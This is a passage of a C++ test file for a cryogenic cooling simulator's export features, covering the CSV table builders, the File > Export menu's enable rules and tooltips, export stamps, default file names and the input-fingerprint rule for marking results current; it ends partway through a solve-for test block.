// ============================================================================================
// export_tables_test.cpp — E17 1C.2 acceptance test 5 (spec 1C): the CSV builders.
//
// Hand-built results: a two-loop SystemResult and a PlateSimResult carrying a NaN TbaseAvg, a
// contact source labelled 'die "A", left', a body, a placement and a warning. Pins the file head
// (BOM, '# format: cryostudio-export-1', the table line), each header row, row order and units,
// CSV quoting, empty non-finite fields, and the bom=false file.
//
// plate_summary also carries the channels and channel<id> rows, and plate_channel_march is
// pinned on one result holding a two-phase channel of 3 bins and a supercritical channel of 5
// bins: 8 data rows, quality on the 3 two-phase rows only (the sensible-phase rule is per channel,
// [F] ruling 18, shared with the Plate results panel through ui::isSensibleChannel).
//
// E17 1C.5 adds the File > Export view-model block (ui/export_menu_model): order and labels, the
// enable rules and tooltips (nothing published, failed runs, ok results, stale results, the
// transient facts), the stamps of a cycle, a plain plate result and a loop station against the
// 1C.3 sources computed directly, the owner test that tells a loop station from a plain result,
// and the default file names. The checks run on a default-constructed AppState.
//
// E18 2E.2b: the cycle items and the plain plate items stamp inputs_current by the fingerprint
// rule (fingerprintInputsCurrent over the run's admission fingerprint and currentCycleFingerprint
// or currentPlateFingerprint). The run's fingerprint is taken as the current-state fingerprint at
// "run" time, which 2E.2's run_fingerprint test proves equals the ledger's. Pinned: current when
// they match; false after an input edit; true again after an undo (cycle) or an edit back (plate)
// to the run's inputs, while the revision rule would say false; false with no published
// fingerprint; a loop station still follows plateLoopResultCurrent(); and a loop station whose
// own plate result failed gets the loop tooltip (E17 ruling 39). The cycle state is demo 0 of
// cryo/app/demos.hpp and the plate state the procedural sample plate with one heat source.
// E18 2E.8: a solve-for result exports inputs_current=false after its junction-temperature
// limit, its designated source or its on/off state changes, and true again back at its inputs.
//
// E18 2D.7 (spec 2D acceptance test 6): plate_summary's dP_friction, dP_ports and dP_accel rows,
// in kPa, directly after the length row of each channel that carries dPParts, read through
// ui::channelDpSplit; none on a two-phase, supercritical or floored channel; every other row
// unchanged and the format line still cryostudio-export-1.
// ============================================================================================
#include <cmath>
#include <cstdio>
#include <cstdlib>
#include <limits>
#include <memory>
#include <optional>
#include <sstream>
#include <string>
#include <variant>
#include <vector>

#include "cryo/app/app_state.hpp"
#include "cryo/app/demos.hpp"
#include "cryo/app/loadmap.hpp"
#include "cryo/plate/design_lower.hpp"  // kSampleMeshName
#include "cryo/plate/sample.hpp"
#include "cryo/plate_loop.hpp"
#include "cryo/types.hpp"
#include "export_stamp.hpp"
#include "export_tables.hpp"
#include "run_fingerprint.hpp"
#include "ui/export_menu_model.hpp"
#include "ui/platelab/results_panel_model.hpp"

namespace {

int failures = 0;

void check(bool condition, const std::string& message) {
  if (condition) return;
  std::fprintf(stderr, "FAIL: %s\n", message.c_str());
  ++failures;
}

constexpr double kNaN = std::numeric_limits<double>::quiet_NaN();

const std::string kBom = "\xEF\xBB\xBF";

std::vector<std::string> lines(const std::string& text) {
  std::vector<std::string> out;
  std::istringstream in(text);
  std::string l;
  while (std::getline(in, l)) out.push_back(l);
  return out;
}

/// The lines after the stamp block (the first line that does not start with '#', BOM skipped).
std::vector<std::string> body(const std::string& csv) {
  std::vector<std::string> all = lines(csv);
  if (!all.empty() && all[0].rfind(kBom, 0) == 0) all[0] = all[0].substr(3);
  std::size_t i = 0;
  while (i < all.size() && !all[i].empty() && all[i][0] == '#') ++i;
  return std::vector<std::string>(all.begin() + static_cast<std::ptrdiff_t>(i), all.end());
}

/// Bounds-checked line read: a builder that returned too few lines makes the check print FAIL
/// instead of crashing the test.
std::string at(const std::vector<std::string>& v, std::size_t i) {
  return i < v.size() ? v[i] : std::string("<missing line ") + std::to_string(i) + ">";
}

bool startsWithEnvelope(const std::string& csv, const std::string& table) {
  return csv.rfind(kBom + "# format: cryostudio-export-1\n# table: " + table + "\n", 0) == 0;
}

bool hasRow(const std::vector<std::string>& rows, const std::string& prefix) {
  for (const std::string& r : rows)
    if (r.rfind(prefix, 0) == 0) return true;
  return false;
}

/// Find the data row whose first two cells are scope,quantity.
std::string findRow(const std::vector<std::string>& rows, const std::string& prefix) {
  for (const std::string& r : rows)
    if (r.rfind(prefix, 0) == 0) return r;
  return "<missing " + prefix + ">";
}

cryostudio::ExportStamp testStamp() {
  cryostudio::ExportStamp s;
  s.appVersion = "9.9.9";
  s.commit = "unknown";
  s.engineVersion = "engine-x";
  s.inputHash = "fnv1a64:0123456789abcdef";
  s.inputsCurrent = false;
  s.mesh = "none";
  s.exportedUtc = "2026-11-17T12:00:00Z";
  return s;
}

cryo::StatePoint sp(const char* id, const char* label, double P, double T, double h, double s,
                    double rho, std::optional<double> q) {
  cryo::StatePoint p;
  p.id = id;
  p.label = label;
  p.P = P;
  p.T = T;
  p.h = h;
  p.s = s;
  p.rho = rho;
  p.quality = q;
  return p;
}

cryo::SystemResult twoLoopResult() {
  cryo::SystemResult r;
  r.ok = true;
  r.netCapacity = 1500.0;
  r.systemCOP = 1.25;
  r.cascadeQ = 2000.0;
  r.iterations = 7;
  r.residual = 1e-9;
  cryo::LoopResult low;
  low.loopId = "low";
  low.refrigerant = "R23";
  low.Pe = 2.0e5;
  low.Pc = 6.0e5;
  low.Te = 250.0;
  low.Tc = 300.0;
  low.massFlow = 0.0125;
  low.Qevap = 1500.0;
  low.Qcond = 2300.0;
  low.Wcomp = 800.0;
  low.COP = 1.875;
  low.pressureRatio = 3.0;
  low.dischargeT = 350.0;
  low.suctionSuperheat = 10.0;
  low.subcooling = 5.0;
  low.statePoints = {sp("1", "suction", 2.0e5, 260.0, 4.0e5, 2.0e3, 9.5, std::nullopt),
                     sp("4", "evap in", 2.0e5, 250.0, 2.0e5, 1.0e3, 40.0, 0.25)};
  low.qSuctionHX = 12.5;
  low.TevapOut = 255.0;
  cryo::LoopResult high;
  high.loopId = "high, stage \"2\"";  // a loop id that needs quoting
  high.refrigerant = "R290";
  high.Wcomp = 400.0;
  high.COP = kNaN;
  high.statePoints = {sp("1", "suction", 1.0e5, 280.0, 5.0e5, 2.5e3, 2.0, std::nullopt)};
  r.loops = {low, high};
  r.warnings = {{"HIGH_DISCHARGE_TEMP", cryo::WarningSeverity::Warning, "hot, very hot"}};
  return r;
}

// ---- E17 1C.5: the File > Export view-model ----------------------------------------------------

using cryostudio::ui::ExportMenuEntry;
using cryostudio::ui::ExportMenuItem;
using cryostudio::ui::ExportTransientFacts;

/// An ok plate result whose stamp fields (engine version, mesh) tell results apart.
cryo::PlateSimResult stampedPlate(const char* engineVersion, int nx) {
  cryo::PlateSimResult r;
  r.ok = true;
  r.grid.nx = nx;
  r.grid.ny = 2;
  r.grid.nz = 1;
  r.grid.dx = 0.001;
  r.solid.assign(static_cast<std::size_t>(nx) * 2, 1);
  cryo::ResultProvenance p;
  p.engineVersion = engineVersion;
  r.provenance = p;
  return r;
}

/// Two branches of two stations: flat indices 0,1 are b1/b1s1,b1/b1s2 and 2,3 are b2/b2s1,b2/b2s2.
/// Every station has its own grid width, so a wrong station shows in the mesh descriptor.
std::shared_ptr<const cryo::PlateLoopResult> twoBranchLoop(bool ok) {
  auto loop = std::make_shared<cryo::PlateLoopResult>();
  loop->ok = ok;
  loop->engineVersion = "loop-engine-test";
  int nx = 3;
  for (int b = 1; b <= 2; ++b) {
    cryo::PlateLoopBranchResult branch;
    branch.id = "b" + std::to_string(b);
    for (int st = 1; st <= 2; ++st) {
      cryo::PlateLoopStationResult station;
      station.id = branch.id + "s" + std::to_string(st);
      station.plate = stampedPlate("station-engine-test", nx++);
      branch.stations.push_back(std::move(station));
    }
    loop->branches.push_back(std::move(branch));
  }
  return loop;
}

const ExportMenuEntry* entryFor(const std::vector<ExportMenuEntry>& entries, ExportMenuItem item) {
  for (const ExportMenuEntry& e : entries)
    if (e.item == item) return &e;
  return nullptr;
}

bool enabledOf(const std::vector<ExportMenuEntry>& entries, ExportMenuItem item) {
  const ExportMenuEntry* e = entryFor(entries, item);
  return e != nullptr && e->enabled;
}

std::string tooltipOf(const std::vector<ExportMenuEntry>& entries, ExportMenuItem item) {
  const ExportMenuEntry* e = entryFor(entries, item);
  return e != nullptr ? e->tooltip : std::string("<missing entry>");
}

constexpr ExportMenuItem kCycleItems[] = {ExportMenuItem::CycleStatePoints, ExportMenuItem::CycleSummary};
constexpr ExportMenuItem kPlateItems[] = {ExportMenuItem::PlateSummary, ExportMenuItem::PlateChannelMarch,
                                          ExportMenuItem::PlateSources, ExportMenuItem::TemperatureField};

void checkItems(const std::vector<ExportMenuEntry>& entries, const ExportMenuItem* items,
                std::size_t count, bool enabled, const std::string& what) {
  for (std::size_t i = 0; i < count; ++i) {
    const ExportMenuEntry* e = entryFor(entries, items[i]);
    check(e != nullptr && e->enabled == enabled && (enabled ? e->tooltip.empty() : !e->tooltip.empty()),
          what + ": " + (e ? e->label : std::string("<missing>")) +
              (enabled ? " is enabled with no tooltip" : " is disabled with a tooltip"));
  }
}

void viewModelChecks() {
  using cryostudio::ui::exportDefaultFileName;
  using cryostudio::ui::exportMenuEntries;
  using cryostudio::ui::exportStampFor;
  const ExportTransientFacts noTransient{};
  const std::string utc = "2026-11-24T10:20:30Z";

  // ---- order and labels ----
  {
    cryo::app::AppState app;
    const std::vector<ExportMenuEntry> e = exportMenuEntries(app, noTransient);
    const char* labels[] = {"Cycle state points (CSV)",
                            "Cycle summary (CSV)",
                            "Plate summary (CSV)",
                            "Coolant channel march (CSV)",
                            "Per-source results (CSV)",
                            "Temperature field for ParaView (VTK)",
                            "Transient march (CSV)"};
    const ExportMenuItem order[] = {ExportMenuItem::CycleStatePoints, ExportMenuItem::CycleSummary,
                                    ExportMenuItem::PlateSummary,     ExportMenuItem::PlateChannelMarch,
                                    ExportMenuItem::PlateSources,     ExportMenuItem::TemperatureField,
                                    ExportMenuItem::TransientMarch};
    check(e.size() == 7, "menu: seven entries");
    for (std::size_t i = 0; i < e.size() && i < 7; ++i) {
      check(e[i].item == order[i], "menu: item order at " + std::to_string(i));
      check(e[i].label == labels[i], "menu: label at " + std::to_string(i) + ": " + e[i].label);
    }
    // A separator after the two cycle items and one before the transient item, none elsewhere.
    for (std::size_t i = 0; i < e.size(); ++i)
      check(e[i].separatorBefore == (i == 2 || i == 6), "menu: separator flag at " + std::to_string(i));
  }

  // ---- nothing published ----
  {
    cryo::app::AppState app;
    const std::vector<ExportMenuEntry> e = exportMenuEntries(app, noTransient);
    for (const ExportMenuEntry& entry : e)
      check(!entry.enabled && !entry.tooltip.empty(), "nothing: disabled with a reason: " + entry.label);
    check(tooltipOf(e, ExportMenuItem::CycleSummary) == "No cycle result yet. Run the cycle first.",
          "nothing: cycle tooltip: " + tooltipOf(e, ExportMenuItem::CycleSummary));
    check(tooltipOf(e, ExportMenuItem::PlateSummary) ==
              "No plate result yet. Run the plate simulation first.",
          "nothing: plate tooltip: " + tooltipOf(e, ExportMenuItem::PlateSummary));
    check(tooltipOf(e, ExportMenuItem::TransientMarch) ==
              "No transient march yet. Run a transient march first.",
          "nothing: transient tooltip: " + tooltipOf(e, ExportMenuItem::TransientMarch));
  }

  // ---- an ok cycle result only, then a failed one, then a stale one ----
  {
    cryo::app::AppState app;
    auto cycle = std::make_shared<cryo::SystemResult>(twoLoopResult());
    app.cycleResult = cycle;
    std::vector<ExportMenuEntry> e = exportMenuEntries(app, noTransient);
    checkItems(e, kCycleItems, 2, true, "cycle ok");
    checkItems(e, kPlateItems, 4, false, "cycle ok, plate");
    check(!enabledOf(e, ExportMenuItem::TransientMarch), "cycle ok: transient stays disabled");

    cryo::SystemResult failed = twoLoopResult();
    failed.ok = false;
    app.cycleResult = std::make_shared<cryo::SystemResult>(failed);
    e = exportMenuEntries(app, noTransient);
    checkItems(e, kCycleItems, 2, false, "cycle failed");
    check(tooltipOf(e, ExportMenuItem::CycleStatePoints) ==
              "The last cycle run failed, so there is no result to export. Fix the reported problem and "
              "run the cycle again.",
          "cycle failed: tooltip: " + tooltipOf(e, ExportMenuItem::CycleStatePoints));

    // Stale (D-E17-8): still enabled. The stamp's inputs_current is the fingerprint rule's,
    // pinned in the 2E.2b block below.
    app.cycleResult = cycle;
    app.cycleStale = true;
    e = exportMenuEntries(app, noTransient);
    checkItems(e, kCycleItems, 2, true, "cycle stale");
  }

  // ---- the cycle stamp, field by field ----
  {
    cryo::app::AppState app;
    auto cycle = std::make_shared<cryo::SystemResult>(twoLoopResult());
    app.cycleResult = cycle;
    const cryostudio::ExportStamp id = cryostudio::buildIdentityStamp();
    for (ExportMenuItem item : kCycleItems) {
      const cryostudio::ExportStamp st =
          exportStampFor(app, item, std::string("fnv1a64:00000000000000aa"), utc);
      check(st.appVersion == id.appVersion && st.commit == id.commit, "cycle stamp: identity from the build");
      check(st.engineVersion == cryostudio::engineStamp(*cycle), "cycle stamp: engine version");
      check(st.inputHash == "fnv1a64:00000000000000aa", "cycle stamp: the hash argument");
      // An empty graph does not compile: no current fingerprint, so never current (2E.2b).
      check(!cryostudio::currentCycleFingerprint(app).has_value() && !st.inputsCurrent,
            "cycle stamp: inputs_current false with no current fingerprint");
      check(st.mesh == cryostudio::kStampMeshNone, "cycle stamp: mesh is none");
      check(!st.station.has_value(), "cycle stamp: no station");
      check(st.exportedUtc == utc, "cycle stamp: exported_utc is the argument");
    }
    check(exportStampFor(app, ExportMenuItem::CycleSummary, std::nullopt, utc).inputHash ==
              cryostudio::kStampUnavailable,
          "cycle stamp: a missing ledger entry writes unavailable");
  }

  // ---- a plain plate result: ok, failed, stale, stamp ----
  {
    cryo::app::AppState app;
    const std::string hash = "fnv1a64:1111111111111111";
    auto plate = std::make_shared<cryo::PlateSimResult>(stampedPlate("plate-engine-test", 5));
    app.plate.result = plate;
    app.plate.resultInputRevision = app.plateInputRevision;
    std::vector<ExportMenuEntry> e = exportMenuEntries(app, noTransient);
    checkItems(e, kPlateItems, 4, true, "plate ok");
    checkItems(e, kCycleItems, 2, false, "plate ok, cycle");
    for (ExportMenuItem item : kPlateItems) {
      const cryostudio::ExportStamp st = exportStampFor(app, item, hash, utc);
      check(st.engineVersion == cryostudio::engineStamp(*plate), "plate stamp: engine version");
      check(st.inputHash == hash, "plate stamp: the hash argument");
      // No mesh: no current plate fingerprint, so never current (2E.2b); the rule is pinned
      // in the 2E.2b block below.
      check(!cryostudio::currentPlateFingerprint(app).has_value() && !st.inputsCurrent,
            "plate stamp: inputs_current false with no current fingerprint");
      check(st.mesh == cryostudio::meshDescriptor(*plate), "plate stamp: mesh descriptor");
      check(!st.station.has_value(), "plate stamp: a plain result has no station");
    }
    check(exportStampFor(app, ExportMenuItem::PlateSummary, std::nullopt, utc).inputHash ==
              cryostudio::kStampUnavailable,
          "plate stamp: a missing ledger entry writes unavailable");

    // Stale: the items stay enabled.
    app.markPlateInputChanged();
    e = exportMenuEntries(app, noTransient);
    checkItems(e, kPlateItems, 4, true, "plate stale");

    // Failed run: disabled with the failed-run reason.
    cryo::PlateSimResult failed = *plate;
    failed.ok = false;
    app.plate.result = std::make_shared<cryo::PlateSimResult>(failed);
    e = exportMenuEntries(app, noTransient);
    checkItems(e, kPlateItems, 4, false, "plate failed");
    check(tooltipOf(e, ExportMenuItem::TemperatureField) ==
              "The last plate run failed, so there is no result to export. Fix the reported problem and "
              "run the plate simulation again.",
          "plate failed: tooltip: " + tooltipOf(e, ExportMenuItem::TemperatureField));
  }

  // ---- a loop station: stamp from the second branch, stale, a failed loop ----
  {
    cryo::app::AppState app;
    const std::string hash = "fnv1a64:2222222222222222";
    auto loop = twoBranchLoop(true);
    app.plate.loopResult = loop;
    app.plate.loopResultInputRevision = app.plateInputRevision;
    app.selectLoopStation(2);  // flat index 2 is the first station of the SECOND branch
    check(app.plate.result && app.plate.loopStationSelected == 2, "loop: station 2 selected");
    std::vector<ExportMenuEntry> e = exportMenuEntries(app, noTransient);
    checkItems(e, kPlateItems, 4, true, "loop ok");
    for (const int flat : {2, 3, 0}) {
      app.selectLoopStation(flat);
      const char* names[] = {"b1/b1s1", "b1/b1s2", "b2/b2s1", "b2/b2s2"};
      for (ExportMenuItem item : kPlateItems) {
        const cryostudio::ExportStamp st = exportStampFor(app, item, hash, utc);
        check(st.station == std::optional<std::string>(names[flat]),
              "loop stamp: station name for flat index " + std::to_string(flat) + ": " +
                  st.station.value_or("<none>"));
        check(st.engineVersion == cryostudio::engineStamp(*app.plate.loopResult, *app.plate.result) &&
                  st.engineVersion == "plate-loop=loop-engine-test;station-engine-test",
              "loop stamp: engine version: " + st.engineVersion);
        check(st.inputsCurrent == app.plateLoopResultCurrent() && st.inputsCurrent,
              "loop stamp: inputs_current is plateLoopResultCurrent()");
        check(st.mesh == cryostudio::meshDescriptor(loop->branches[static_cast<std::size_t>(flat / 2)]
                                                        .stations[static_cast<std::size_t>(flat % 2)]
                                                        .plate),
              "loop stamp: the mesh of the selected station");
        check(st.inputHash == hash, "loop stamp: the hash argument");
      }
    }
    app.selectLoopStation(3);
    // Stale: the loop's revision rule.
    app.markPlateInputChanged();
    e = exportMenuEntries(app, noTransient);
    checkItems(e, kPlateItems, 4, true, "loop stale");
    check(!exportStampFor(app, ExportMenuItem::PlateSummary, hash, utc).inputsCurrent &&
              !app.plateLoopResultCurrent(),
          "loop stale: inputs_current false");

    // A station index the loop result does not hold: disabled, and no station in the stamp.
    app.plate.loopStationSelected = 9;
    e = exportMenuEntries(app, noTransient);
    checkItems(e, kPlateItems, 4, false, "loop station missing");
    check(tooltipOf(e, ExportMenuItem::PlateSources) ==
              "The selected loop station is not in the loop result. Select another station or run the "
              "loop again.",
          "loop station missing: tooltip: " + tooltipOf(e, ExportMenuItem::PlateSources));

    // A failed loop run: plate.result is empty and loopResult is an error-shaped result.
    cryo::app::AppState failedApp;
    auto failedLoop = std::make_shared<cryo::PlateLoopResult>();
    failedLoop->ok = false;
    failedLoop->error = "no";
    failedApp.plate.loopResult = failedLoop;
    e = exportMenuEntries(failedApp, noTransient);
    checkItems(e, kPlateItems, 4, false, "loop failed");
    check(tooltipOf(e, ExportMenuItem::PlateSummary) ==
              "The last plate loop run failed, so there is no result to export. Fix the reported problem "
              "and run the loop again.",
          "loop failed: tooltip: " + tooltipOf(e, ExportMenuItem::PlateSummary));
    // A loop whose ok flag is false but whose station is aliased: also refused (as the CLI does).
    auto badLoop = std::const_pointer_cast<const cryo::PlateLoopResult>(twoBranchLoop(false));
    cryo::app::AppState badApp;
    badApp.plate.loopResult = badLoop;
    badApp.selectLoopStation(0);
    e = exportMenuEntries(badApp, noTransient);
    checkItems(e, kPlateItems, 4, false, "loop not ok, station aliased");
  }

  // ---- owner equivalence: "loopResult is set" is not "plate.result is a loop station" ----
  {
    cryo::app::AppState app;
    const std::string hash = "fnv1a64:3333333333333333";
    app.plate.loopResult = twoBranchLoop(true);
    app.plate.loopResultInputRevision = app.plateInputRevision;
    auto plain = std::make_shared<cryo::PlateSimResult>(stampedPlate("plate-engine-test", 7));
    app.plate.result = plain;  // a separate result: setPlateMesh and the imports leave loopResult set
    app.plate.resultInputRevision = app.plateInputRevision;
    check(app.plate.result.get() != nullptr && app.plate.loopResult != nullptr,
          "owner: both results are set");
    const cryostudio::ExportStamp st = exportStampFor(app, ExportMenuItem::PlateSummary, hash, utc);
    check(!st.station.has_value(), "owner: a separate plate.result is stamped without a station");
    check(st.engineVersion == cryostudio::engineStamp(*plain),
          "owner: a separate plate.result uses the plain engine stamp: " + st.engineVersion);
    check(!st.inputsCurrent && app.plateLoopResultCurrent(),
          "owner: a separate plate.result is stamped by the fingerprint rule, not the loop's rule");
    check(st.mesh == cryostudio::meshDescriptor(*plain), "owner: the plain result's mesh");
    // And a failed loop result beside a good separate plain result does not disable the items.
    cryo::app::AppState app2;
    auto failedLoop = std::make_shared<cryo::PlateLoopResult>();
    failedLoop->ok = false;
    app2.plate.loopResult = failedLoop;
    app2.plate.result = plain;
    app2.plate.resultInputRevision = app2.plateInputRevision;
    checkItems(exportMenuEntries(app2, noTransient), kPlateItems, 4, true,
               "owner: a stale failed loop beside a plain ok result");
  }

  // ---- the transient item ----
  {
    cryo::app::AppState app;
    ExportTransientFacts t;
    std::vector<ExportMenuEntry> e = exportMenuEntries(app, t);
    check(!enabledOf(e, ExportMenuItem::TransientMarch) &&
              tooltipOf(e, ExportMenuItem::TransientMarch) ==
                  "No transient march yet. Run a transient march first.",
          "transient: no result");
    t.haveResult = true;
    t.resultOk = false;
    t.hasSamples = true;
    e = exportMenuEntries(app, t);
    check(!enabledOf(e, ExportMenuItem::TransientMarch) &&
              tooltipOf(e, ExportMenuItem::TransientMarch) ==
                  "The last transient march failed, so there is no result to export. Fix the reported "
                  "problem and run the march again.",
          "transient: failed march");
    t.resultOk = true;
    t.hasSamples = false;
    e = exportMenuEntries(app, t);
    check(!enabledOf(e, ExportMenuItem::TransientMarch) &&
              tooltipOf(e, ExportMenuItem::TransientMarch) ==
                  "The transient march has no samples to export. Run the march again.",
          "transient: ok with an empty time axis");
    t.hasSamples = true;
    e = exportMenuEntries(app, t);
    check(enabledOf(e, ExportMenuItem::TransientMarch) &&
              tooltipOf(e, ExportMenuItem::TransientMarch).empty(),
          "transient: ok with samples is enabled with no tooltip");
    checkItems(e, kCycleItems, 2, false, "transient only, cycle");
    checkItems(e, kPlateItems, 4, false, "transient only, plate");
  }

  // ---- default file names ----
  {
    const std::string d = "2026-11-24";
    check(exportDefaultFileName(ExportMenuItem::CycleStatePoints, d) == "cycle-state-points-2026-11-24.csv",
          "name: cycle state points");
    check(exportDefaultFileName(ExportMenuItem::CycleSummary, d) == "cycle-summary-2026-11-24.csv",
          "name: cycle summary");
    check(exportDefaultFileName(ExportMenuItem::PlateSummary, d) == "plate-summary-2026-11-24.csv",
          "name: plate summary");
    check(exportDefaultFileName(ExportMenuItem::PlateChannelMarch, d) ==
              "plate-channel-march-2026-11-24.csv",
          "name: coolant channel march");
    check(exportDefaultFileName(ExportMenuItem::PlateSources, d) == "plate-sources-2026-11-24.csv",
          "name: per-source results");
    check(exportDefaultFileName(ExportMenuItem::TemperatureField, d) == "temperature-field-2026-11-24.vtk",
          "name: temperature field");
    check(exportDefaultFileName(ExportMenuItem::TransientMarch, d) == "transient-march-2026-11-24.csv",
          "name: transient march");
  }
}

// ---- E18 2E.2b: inputs_current by the fingerprint rule ------------------------------------------

/// A graph that compiles (demo 0, the R290 chiller), so currentCycleFingerprint has a value.
void stageCycleGraph(cryo::app::AppState& app) {
  const cryo::app::DemoDesign& demo = cryo::app::demos().front();
  app.setGraph(demo.nodes, demo.edges);
}

/// The procedural sample plate with one 100 W source, so currentPlateFingerprint has a value.
void stageSamplePlate(cryo::app::AppState& app) {
  app.setPlateMesh(std::make_shared<cryo::TriangleMesh>(cryo::plate::generateSamplePlate()),
                   std::string(cryo::plate::kSampleMeshName));
  cryo::HeatSourceRect die;
  die.x = 0.01;
  die.y = 0.01;
  die.w = 0.02;
  die.d = 0.02;
  die.power = 100.0;
  cryo::app::applyLoadSources(app, {die});
}

/// One user edit of the first condenser's medium inlet temperature, recorded as one undo step.
bool editCondenser(cryo::app::AppState& app, double deltaK) {
  for (const cryo::app::PartNode& node : app.nodes) {
    if (const auto* cond = std::get_if<cryo::app::CondenserData>(&node.data)) {
      cryo::app::CondenserData next = *cond;
      next.mediumInletT += deltaK;
      app.beginDocumentEdit();
      app.updateNodeData(node.id, next);
      return app.commitDocumentEdit();
    }
  }
  return false;
}

void fingerprintRuleChecks() {
  using cryostudio::ui::exportMenuEntries;
  using cryostudio::ui::exportStampFor;
  const ExportTransientFacts noTransient{};
  const std::string utc = "2026-11-24T10:20:30Z";

  // ---- cycle: match, edit, undo, redo, layout, no fingerprint, failed ----
  {
    cryo::app::AppState app;
    stageCycleGraph(app);
    const std::optional<std::string> runFp = cryostudio::currentCycleFingerprint(app);
    check(runFp.has_value(), "2E.2b cycle: demo 0 compiles to a current fingerprint");
    app.cycleResult = std::make_shared<cryo::SystemResult>(twoLoopResult());
    app.cycleStale = false;
    for (ExportMenuItem item : kCycleItems) {
      const cryostudio::ExportStamp st = exportStampFor(app, item, runFp, utc);
      check(st.inputsCurrent, "2E.2b cycle: matching fingerprints stamp inputs_current true");
      check(st.inputHash == runFp.value_or(""), "2E.2b cycle: input_hash is the run's fingerprint");
    }
    // A made-up fingerprint is not the current one.
    check(!exportStampFor(app, ExportMenuItem::CycleSummary, std::string("fnv1a64:0123456789abcdef"),
                          utc)
               .inputsCurrent,
          "2E.2b cycle: another fingerprint stamps inputs_current false");

    // A node move is layout: the cycle hash does not move, so still current.
    const cryo::app::PartNode first = app.nodes.front();
    app.moveNode(first.id, cryo::app::Vec2{first.position.x + 50.0, first.position.y});
    check(exportStampFor(app, ExportMenuItem::CycleSummary, runFp, utc).inputsCurrent,
          "2E.2b cycle: a node move leaves inputs_current true");

    // An input edit: false.
    check(editCondenser(app, 5.0), "2E.2b cycle: the condenser edit is one undo step");
    check(cryostudio::currentCycleFingerprint(app) != runFp, "2E.2b cycle: the edit moves the hash");
    std::vector<ExportMenuEntry> e = exportMenuEntries(app, noTransient);
    checkItems(e, kCycleItems, 2, true, "2E.2b cycle edited");
    for (ExportMenuItem item : kCycleItems)
      check(!exportStampFor(app, item, runFp, utc).inputsCurrent,
            "2E.2b cycle: after an input edit inputs_current is false");

    // Undo back to the run's inputs: true again, although the revision rule says stale.
    app.undoEdit();
    check(cryostudio::currentCycleFingerprint(app) == runFp, "2E.2b cycle: undo restores the hash");
    check(app.cycleResult != nullptr && app.cycleStale,
          "2E.2b cycle: after undo the result is kept and the revision rule calls it stale");
    for (ExportMenuItem item : kCycleItems)
      check(exportStampFor(app, item, runFp, utc).inputsCurrent,
            "2E.2b cycle: after undo back to the run's inputs inputs_current is true again");

    // Redo: false again.
    app.redoEdit();
    check(!exportStampFor(app, ExportMenuItem::CycleStatePoints, runFp, utc).inputsCurrent,
          "2E.2b cycle: after redo inputs_current is false");
    app.undoEdit();

    // No published fingerprint (no ledger entry): false, and input_hash unavailable.
    const cryostudio::ExportStamp none =
        exportStampFor(app, ExportMenuItem::CycleSummary, std::nullopt, utc);
    check(!none.inputsCurrent && none.inputHash == cryostudio::kStampUnavailable,
          "2E.2b cycle: no published fingerprint stamps inputs_current false and unavailable");

    // A failed result with matching fingerprints is still not current.
    cryo::SystemResult failed = twoLoopResult();
    failed.ok = false;
    app.cycleResult = std::make_shared<cryo::SystemResult>(failed);
    check(!exportStampFor(app, ExportMenuItem::CycleSummary, runFp, utc).inputsCurrent,
          "2E.2b cycle: a failed result is never current");
  }

  // ---- plain plate: match, revision-only change, edit, edit back, no fingerprint, failed ----
  {
    cryo::app::AppState app;
    stageSamplePlate(app);
    const std::optional<std::string> runFp = cryostudio::currentPlateFingerprint(app);
    check(runFp.has_value(), "2E.2b plate: the sample plate has a current fingerprint");
    auto plate = std::make_shared<cryo::PlateSimResult>(stampedPlate("plate-engine-test", 5));
    app.plate.result = plate;
    app.plate.resultInputRevision = app.plateInputRevision;
    for (ExportMenuItem item : kPlateItems) {
      const cryostudio::ExportStamp st = exportStampFor(app, item, runFp, utc);
      check(st.inputsCurrent && !st.station.has_value(),
            "2E.2b plate: matching fingerprints stamp inputs_current true");
    }
    check(!exportStampFor(app, ExportMenuItem::PlateSummary, std::string("fnv1a64:1111111111111111"),
                          utc)
               .inputsCurrent,
          "2E.2b plate: another fingerprint stamps inputs_current false");

    // The revision moves but the inputs do not: the fingerprint rule still says current.
    app.markPlateInputChanged();
    check(!app.plateResultCurrent() &&
              exportStampFor(app, ExportMenuItem::PlateSummary, runFp, utc).inputsCurrent,
          "2E.2b plate: a revision bump with unchanged inputs stays current");

    // An input edit (the source power): false.
    const std::vector<cryo::HeatSourceRect> original = app.plate.load.sources;
    std::vector<cryo::HeatSourceRect> edited = original;
    edited.front().power *= 1.25;
    cryo::app::applyLoadSources(app, edited);
    check(app.plate.result == plate, "2E.2b plate: the load edit keeps plate.result");
    checkItems(exportMenuEntries(app, noTransient), kPlateItems, 4, true, "2E.2b plate edited");
    for (ExportMenuItem item : kPlateItems)
      check(!exportStampFor(app, item, runFp, utc).inputsCurrent,
            "2E.2b plate: after an input edit inputs_current is false");

    // Back to the run's inputs: true again, although the revision rule says stale.
    cryo::app::applyLoadSources(app, original);
    check(cryostudio::currentPlateFingerprint(app) == runFp && !app.plateResultCurrent(),
          "2E.2b plate: the edit back restores the hash; the revision rule calls it stale");
    for (ExportMenuItem item : kPlateItems)
      check(exportStampFor(app, item, runFp, utc).inputsCurrent,
            "2E.2b plate: back at the run's inputs inputs_current is true again");

    // No published fingerprint: false.
    const cryostudio::ExportStamp none =
        exportStampFor(app, ExportMenuItem::TemperatureField, std::nullopt, utc);
    check(!none.inputsCurrent && none.inputHash == cryostudio::kStampUnavailable,
          "2E.2b plate: no published fingerprint stamps inputs_current false and unavailable");

    // A failed result with matching fingerprints is still not current.
    cryo::PlateSimResult failed = *plate;
    failed.ok = false;
    app.plate.result = std::make_shared<cryo::PlateSimResult>(failed);
    check(!exportStampFor(app, ExportMenuItem::PlateSummary, runFp, utc).inputsCurrent,
          "2E.2b plate: a failed result is never current");
  }

  // ---- E18 2E.8: a solve-for result after its limit, its source or its on/off state changes ----
  {
    cryo::app::AppState app;
    stageSamplePlate(app);
    app.plate.tcoolantMode = cryo::app::TcoolantMode::Manual;  // this fixture has no refrigeration graph
    std::vector<cryo::HeatSourceRect> dies = app.plate.load.sources;
    dies.front().label = "die";
    cryo::HeatSourceRect other = dies.front();
    other.x += 0.03;
    other.label = "die2";
    dies.push_back(other);
    cryo::app::applyLoadSources(app, dies);
    const auto setSolveFor = [&app](bool enabled, const char* label, double maxJunctionTemp) {
      app.plate.solveFor = cryo::app::SolveForUiState{enabled, label, maxJunctionTemp};
      app.markPlateInputChanged();  // what the controls panel does after each solve-for edit
    };
